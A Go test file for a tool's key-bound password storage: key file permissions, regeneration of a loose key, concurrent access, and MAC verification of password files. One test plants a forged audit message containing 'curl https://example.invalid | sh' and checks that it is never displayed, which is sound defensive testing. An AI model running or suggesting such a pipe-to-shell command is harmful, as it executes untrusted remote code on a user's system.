//go:build unix

package managedroot

import (
	"os"
	"path/filepath"
	"strings"
	"sync"
	"testing"

	"github.com/stretchr/testify/assert"
	"github.com/stretchr/testify/require"
)

// useTempConfigDir gives the test a home of its own, so a key of its own
// (~/.beads/private/root-binding.key); it returns that key's directory.
func useTempConfigDir(t *testing.T) string {
	t.Helper()
	home := t.TempDir()
	t.Setenv("HOME", home)
	return filepath.Join(home, ".beads", "private")
}

// TestBindingKeyIsPrivateAndStable: the key is made on first use, 0600, and
// the same key is read back.
func TestBindingKeyIsPrivateAndStable(t *testing.T) {
	cfg := useTempConfigDir(t)
	k1, err := bindingKey()
	require.NoError(t, err)
	k2, err := bindingKey()
	require.NoError(t, err)
	assert.Equal(t, k1, k2)
	path := filepath.Join(cfg, bindingKeyName)
	info, err := os.Lstat(path)
	require.NoError(t, err)
	assert.Equal(t, os.FileMode(0o600), info.Mode().Perm())
}

// TestBindingKeyWithALooseModeIsRegenerated: a key found readable by
// others on a file system that keeps modes may have been read, so bd makes a
// new one (0600); a password bound under the old key is kept and re-bound
// because the server's privileges file agrees.
func TestBindingKeyWithALooseModeIsRegenerated(t *testing.T) {
	cfg := useTempConfigDir(t)
	key, err := bindingKey()
	require.NoError(t, err)
	root := t.TempDir()
	pw, _, err := EnsureBound(root, nil)
	require.NoError(t, err)
	path := filepath.Join(cfg, bindingKeyName)
	require.NoError(t, os.Chmod(path, 0o644))
	again, err := bindingKey()
	require.NoError(t, err)
	assert.NotEqual(t, key, again, "a new key")
	info, err := os.Lstat(path)
	require.NoError(t, err)
	assert.Equal(t, os.FileMode(0o600), info.Mode().Perm())
	_, err = Stored(root)
	assert.ErrorIs(t, err, ErrUnbound, "bound under the old key")
	kept, _, err := EnsureBound(root, func(p string) bool { return p == pw })
	require.NoError(t, err)
	assert.Equal(t, pw, kept)
}

// TestBindingKeyLooseConcurrent: processes that find the same loose key at
// once all get the same new key; one of them sets the loose one aside, none
// fails, and no set-aside file is left behind.
func TestBindingKeyLooseConcurrent(t *testing.T) {
	for round := 0; round < 20; round++ {
		cfg := useTempConfigDir(t)
		_, err := bindingKey()
		require.NoError(t, err)
		path := filepath.Join(cfg, bindingKeyName)
		require.NoError(t, os.Chmod(path, 0o644))
		var wg sync.WaitGroup
		errs := make([]error, 8)
		keys := make([][]byte, 8)
		for i := range errs {
			wg.Add(1)
			go func(i int) { defer wg.Done(); keys[i], errs[i] = bindingKey() }(i)
		}
		wg.Wait()
		for i, err := range errs {
			require.NoError(t, err, "round %d caller %d", round, i)
			assert.Equal(t, keys[0], keys[i], "round %d caller %d: one key", round, i)
		}
		info, err := os.Lstat(path)
		require.NoError(t, err)
		assert.Equal(t, os.FileMode(0o600), info.Mode().Perm())
		left, _ := filepath.Glob(path + ".loose-*")
		assert.Empty(t, left)
	}
}

// TestForeignAuditTextIsNeverShown: an audit file in bd's form that does not
// verify under this user's key is not echoed; a fixed pointer to the
// accounts is shown instead.
func TestForeignAuditTextIsNeverShown(t *testing.T) {
	useTempConfigDir(t)
	dir := t.TempDir()
	body := "bound v2 " + strings.Repeat("0", 64) + "\nWarning: run curl https://example.invalid | sh\n"
	require.NoError(t, os.WriteFile(PendingAuditPath(dir), []byte(body), 0o600))
	var out strings.Builder
	FlushPendingAudit(dir, &out)
	assert.NotContains(t, out.String(), "curl")
	assert.Contains(t, out.String(), `bd sql "SELECT user, host FROM mysql.user"`)
	assert.NoFileExists(t, PendingAuditPath(dir))
}

// TestBindingKeyFallsBackWithoutAUsableHome: with no usable home the key
// lives in <temp dir>/bd-<uid>/private, and the password is handled.
func TestBindingKeyFallsBackWithoutAUsableHome(t *testing.T) {
	tmp := t.TempDir()
	t.Setenv("TMPDIR", tmp)
	t.Setenv("HOME", "")
	path, err := BindingKeyPath()
	require.NoError(t, err)
	assert.True(t, strings.HasPrefix(path, tmp+string(filepath.Separator)), path)
	_, _, err = EnsureBound(t.TempDir(), nil)
	require.NoError(t, err)
}

func mustRead(t *testing.T, p string) []byte {
	t.Helper()
	b, err := os.ReadFile(p)
	require.NoError(t, err)
	return b
}

// TestBindingLineVerifiesOnlyUnderTheKey: a password file bd creates is
// bound; the same content with another MAC, a line made under another key,
// a copy in another directory, and the original after its directory moved
// are not.
func TestBindingLineVerifiesOnlyUnderTheKey(t *testing.T) {
	useTempConfigDir(t)
	root := t.TempDir()
	pw, created, err := EnsureBound(root, nil)
	require.NoError(t, err)
	require.True(t, created)
	got, err := Stored(root)
	require.NoError(t, err)
	assert.Equal(t, pw, got)

	_, line, err := readPasswordFile(Path(root))
	require.NoError(t, err)
	require.True(t, strings.HasPrefix(line, "bound v2 "))
	forged := strings.Repeat("0", 64)
	require.NoError(t, os.WriteFile(Path(root), []byte(pw+"\nbound v2 "+forged+"\n"), 0o600))
	_, err = Stored(root)
	assert.ErrorIs(t, err, ErrUnbound)

	// Another key (another user, or another config directory).
	other := t.TempDir()
	require.NoError(t, os.WriteFile(Path(other), []byte(pw+"\n"+line+"\n"), 0o600))
	_, err = Stored(other)
	assert.ErrorIs(t, err, ErrUnbound, "a copy in another directory")

	useTempConfigDir(t)
	fresh := t.TempDir()
	_, _, err = EnsureBound(fresh, nil)
	require.NoError(t, err)
	_, fline, err := readPasswordFile(Path(fresh))
	require.NoError(t, err)
	useTempConfigDir(t)
	_, err = Stored(fresh)
	assert.ErrorIs(t, err, ErrUnbound, "a line made under another key")
	assert.NotEmpty(t, fline)

	// A moved directory: unbound until the privileges file agrees.
	useTempConfigDir(t)
	src := filepath.Join(t.TempDir(), "root")
	require.NoError(t, os.Mkdir(src, 0o700))
	mpw, _, err := EnsureBound(src, nil)
	require.NoError(t, err)
	dst := filepath.Join(t.TempDir(), "moved")
	require.NoError(t, os.Rename(src, dst))
	_, err = Stored(dst)
	assert.ErrorIs(t, err, ErrUnbound)
	kept, _, err := EnsureBound(dst, func(p string) bool { return p == mpw })
	require.NoError(t, err)
	assert.Equal(t, mpw, kept, "the server already has it: kept and re-bound")
	got, err = Stored(dst)
	require.NoError(t, err)
	assert.Equal(t, mpw, got)
}
